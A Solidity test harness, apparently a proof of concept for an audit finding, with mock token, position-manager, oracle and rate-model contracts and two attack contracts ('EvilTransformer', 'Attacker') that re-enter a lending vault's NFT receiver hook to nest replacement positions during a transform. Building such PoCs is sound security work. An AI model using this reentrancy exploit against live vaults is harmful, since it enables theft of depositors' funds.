// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "@openzeppelin/contracts/token/ERC721/IERC721Receiver.sol";
import "v3-periphery/interfaces/INonfungiblePositionManager.sol";
import "../interfaces/IV3Oracle.sol";
import "../interfaces/IInterestRateModel.sol";
import "../interfaces/IVault.sol";

// Minimal ERC20 used as the lending asset
contract MockAsset is IERC20 {
    mapping(address => uint256) public override balanceOf;
    mapping(address => mapping(address => uint256)) public override allowance;
    uint256 public override totalSupply;

    function name() external pure returns (string memory) { return "Mock"; }
    function symbol() external pure returns (string memory) { return "MCK"; }
    function decimals() external pure returns (uint8) { return 18; }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function transfer(address to, uint256 amount) external override returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }

    function approve(address spender, uint256 amount) external override returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external override returns (bool) {
        uint256 a = allowance[from][msg.sender];
        if (a != type(uint256).max) {
            allowance[from][msg.sender] = a - amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        emit Transfer(from, to, amount);
        return true;
    }
}

// Minimal Uniswap v3 position manager mock with safe-transfer receiver hook
contract MockPositionManager is INonfungiblePositionManager {
    mapping(uint256 => address) public override ownerOf;
    address public token0;
    address public token1;

    constructor(address _token0, address _token1) {
        token0 = _token0;
        token1 = _token1;
    }

    function mintTo(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }

    function factory() external pure override returns (address) {
        return address(0);
    }

    function positions(uint256)
        external
        view
        override
        returns (
            uint96,
            address,
            address _t0,
            address _t1,
            uint24,
            int24,
            int24,
            uint128,
            uint256,
            uint256,
            uint128,
            uint128
        )
    {
        return (0, address(0), token0, token1, 0, 0, 0, uint128(1e18), 0, 0, 0, 0);
    }

    function decreaseLiquidity(DecreaseLiquidityParams calldata) external pure override returns (uint256, uint256) {
        return (0, 0);
    }

    function collect(CollectParams calldata) external pure override returns (uint256, uint256) {
        return (0, 0);
    }

    function approve(address, uint256) external override {}

    function permit(address, uint256, uint256, uint8, bytes32, bytes32) external override {}

    function safeTransferFrom(address from, address to, uint256 tokenId) external override {
        _move(from, to, tokenId, "");
    }

    function safeTransferFrom(address from, address to, uint256 tokenId, bytes calldata data) external override {
        _move(from, to, tokenId, data);
    }

    function _move(address from, address to, uint256 tokenId, bytes memory data) internal {
        ownerOf[tokenId] = to;
        // every recipient in this harness is a contract that implements the hook
        IERC721Receiver(to).onERC721Received(msg.sender, from, tokenId, data);
    }
}

contract MockOracle is IV3Oracle {
    function getValue(uint256, address) external pure override returns (uint256, uint256, uint256, uint256) {
        // huge collateral value so loans are always healthy
        return (1e40, 0, 0, 0);
    }

    function getPositionBreakdown(uint256)
        external
        pure
        override
        returns (address, address, uint24, uint128, uint256, uint256, uint128, uint128)
    {
        return (address(0), address(0), 0, 0, 0, 0, 0, 0);
    }
}

contract MockRateModel is IInterestRateModel {
    function getRatesPerSecondX96(uint256, uint256) external pure override returns (uint256, uint256) {
        return (0, 0);
    }
}

// Receives NFTs without re-entering (used as the buffer position owner)
contract PassiveHolder is IERC721Receiver {
    function onERC721Received(address, address, uint256, bytes calldata) external pure override returns (bytes4) {
        return IERC721Receiver.onERC721Received.selector;
    }
}

// The transformer whitelisted by the vault; on invocation it pushes a replacement
// position into the vault, entering onERC721Received in transform mode.
contract EvilTransformer {
    INonfungiblePositionManager public nft;
    address public vault;
    uint256 public replacementTokenId;

    constructor(INonfungiblePositionManager _nft, address _vault, uint256 _replacementTokenId) {
        nft = _nft;
        vault = _vault;
        replacementTokenId = _replacementTokenId;
    }

    fallback() external {
        nft.safeTransferFrom(address(this), vault, replacementTokenId, abi.encode(address(this)));
    }
}

// Borrower that re-enters during the NFT return in _cleanupLoan to push a second
// replacement position, triggering a nested onERC721Received replacement.
contract Attacker is IERC721Receiver {
    IVault public vault;
    INonfungiblePositionManager public nft;
    uint256 public loanTokenId;
    uint256 public reentryTokenId;
    bool public armed;

    constructor(IVault _vault, INonfungiblePositionManager _nft, uint256 _loanTokenId, uint256 _reentryTokenId) {
        vault = _vault;
        nft = _nft;
        loanTokenId = _loanTokenId;
        reentryTokenId = _reentryTokenId;
    }

    function initLoan(uint256 borrowAssets) external {
        vault.create(loanTokenId, address(this));
        vault.borrow(loanTokenId, borrowAssets);
    }

    function attack(address transformer) external {
        armed = true;
        vault.transform(loanTokenId, transformer, "");
    }

    function onERC721Received(address, address, uint256, bytes calldata) external override returns (bytes4) {
        if (armed) {
            armed = false;
            nft.safeTransferFrom(address(this), address(vault), reentryTokenId, abi.encode(address(this)));
        }
        return IERC721Receiver.onERC721Received.selector;
    }
}
